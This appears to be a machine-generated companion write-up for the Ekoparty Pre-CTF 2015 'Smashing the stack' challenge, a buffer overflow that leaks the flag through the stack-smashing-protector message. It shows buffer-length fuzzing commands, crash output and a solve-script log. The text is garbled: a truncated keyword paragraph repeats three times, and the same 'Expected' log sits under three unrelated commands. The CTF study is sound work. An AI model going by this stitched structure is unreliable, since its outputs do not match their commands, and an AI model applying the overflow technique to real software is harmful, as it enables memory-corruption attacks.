# EKOPARTY PRE-CTF 2015: Smashing the stack for fun and profit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-34365BBE81BBDA3B`
> Repository: ctfs/write-ups-2015
> Original path: ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Ekoparty Pre CTF 2015
**Difficulty:** 

## Description

by polym This writeup is based on following writeups:

## Concept

by polym This writeup is based on following writeups:

## Objective

Reproduce the documented solution for EKOPARTY PRE-CTF 2015: Smashing the stack for fun and profit and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Meta
- Meta (command 2)
- Meta (command 3)

## Tools

netcat, python, file, radare2

## Phases

### analysis: Meta

Keywords: Stack Overflow Stack Smashing Protector Memory Leak Source Canary We are given a x86-64bit non-stripped ELF for Linux, zipped: We have to provide a flag file named flag.txt in order to run it: echo "<REDACTED_FLAG>" > flag.txt . Running it: We receive an address and can input a username. Decompiling main using radare2: We can see the following: putenv sets 'LIBC_FATAL_STDERR_=1' The content of flag.txt is read with fgets into the stack at rbp-0x110 using size 0x20 The point

```bash
file ./xpl
xpl: ELF 64-bit LSB  executable, x86-64, version 1 (GNU/Linux), statically linked, for GNU/Linux 2.6.24, BuildID[sha1]=1856a84cc2663caa91e1511a2f0691652201fb95, not stripped
```

**Expected:** $ p solve.py 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff8774bc50
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 372 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff98b86300
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 373 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffabd54120
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 374 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffd6f46f40
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 375 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff5a11db40
[+] Recieving all data: Done (73B)
[*] Program './xpl' stopped with exit code -6
[ 376 ]: *** stack smashing detected ***: <REDACTED_FLAG>
 terminated

### analysis: Meta (command 2)

Keywords: Stack Overflow Stack Smashing Protector Memory Leak Source Canary We are given a x86-64bit non-stripped ELF for Linux, zipped: We have to provide a flag file named flag.txt in order to run it: echo "<REDACTED_FLAG>" > flag.txt . Running it: We receive an address and can input a username. Decompiling main using radare2: We can see the following: putenv sets 'LIBC_FATAL_STDERR_=1' The content of flag.txt is read with fgets into the stack at rbp-0x110 using size 0x20 The point

```bash
./xpl
Interesting data loaded at 0x7fffd209a1e0
Your username? hello
```

**Expected:** $ p solve.py 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff8774bc50
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 372 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff98b86300
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 373 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffabd54120
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 374 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffd6f46f40
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 375 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff5a11db40
[+] Recieving all data: Done (73B)
[*] Program './xpl' stopped with exit code -6
[ 376 ]: *** stack smashing detected ***: <REDACTED_FLAG>
 terminated

### analysis: Meta (command 3)

Keywords: Stack Overflow Stack Smashing Protector Memory Leak Source Canary We are given a x86-64bit non-stripped ELF for Linux, zipped: We have to provide a flag file named flag.txt in order to run it: echo "<REDACTED_FLAG>" > flag.txt . Running it: We receive an address and can input a username. Decompiling main using radare2: We can see the following: putenv sets 'LIBC_FATAL_STDERR_=1' The content of flag.txt is read with fgets into the stack at rbp-0x110 using size 0x20 The point

```bash
p -c 'print "A"*0x130' | ./xpl
Interesting data loaded at 0x7fff92f891e0
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x200' | ./xpl
Interesting data loaded at 0x7fff35f3c2b0
Your username? Segmentation fault (core dumped)

p -c 'print "A"*0x1b0' | ./xpl
Interesting data loaded at 0x7fff7061bff0
Your username? Segmentation fault (core dumped)

p -c 'print "A"*0x160' | ./xpl
Interesting data loaded at 0x7fff41fed390
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x180' | ./xpl
Interesting data loaded at 0x7fffe93c0d40
Your username? Segmentation fault (core dumped)

p -c 'print "A"*0x170' | ./xpl
Interesting data loaded at 0x7fffa9202d80
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x178' | ./xpl
Interesting data loaded at 0x7fffaf92d6d0
Your username? *** stack smashing detected ***:  terminated
Aborted (core dumped)

p -c 'print "A"*0x174' | ./xpl
Interesting data loaded at 0x7fff524293b0
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x176' | ./xpl
Interesting data loaded at 0x7fffc44993b0
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x177' | ./xpl
Interesting data loaded at 0x7fffee2d14f0
Your username? *** stack smashing detected ***: ./xpl terminated
Aborted (core dumped)

p -c 'print "A"*0x178' | ./xpl
Interesting data loaded at 0x7fff2a131a20
Your username? *** stack smashing detected ***:  terminated
Aborted (core dumped)

p -c 'print "A"*0x179' | ./xpl
Interesting data loaded at 0x7fffbe5440d0
Your username? *** stack smashing detected ***:  terminated
Aborted (core dumped)

p -c 'print "A"*0x17a' | ./xpl
Interesting data loaded at 0x7fff9f21abf0
Your username? Segmentation fault (core dumped)
```

**Expected:** $ p solve.py 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff8774bc50
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 372 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff98b86300
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 373 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffabd54120
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 374 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fffd6f46f40
[+] Recieving all data: Done (0B)
[*] Program './xpl' stopped with exit code -11
[ 375 ]: 
[+] Started program './xpl'
[*] Leaked Buffer Addr: 0x7fff5a11db40
[+] Recieving all data: Done (73B)
[*] Program './xpl' stopped with exit code -6
[ 376 ]: *** stack smashing detected ***: <REDACTED_FLAG>
 terminated

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/ekoparty-pre-ctf-2015/pwn/smashing-the-stack-for-fun-and-profit/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
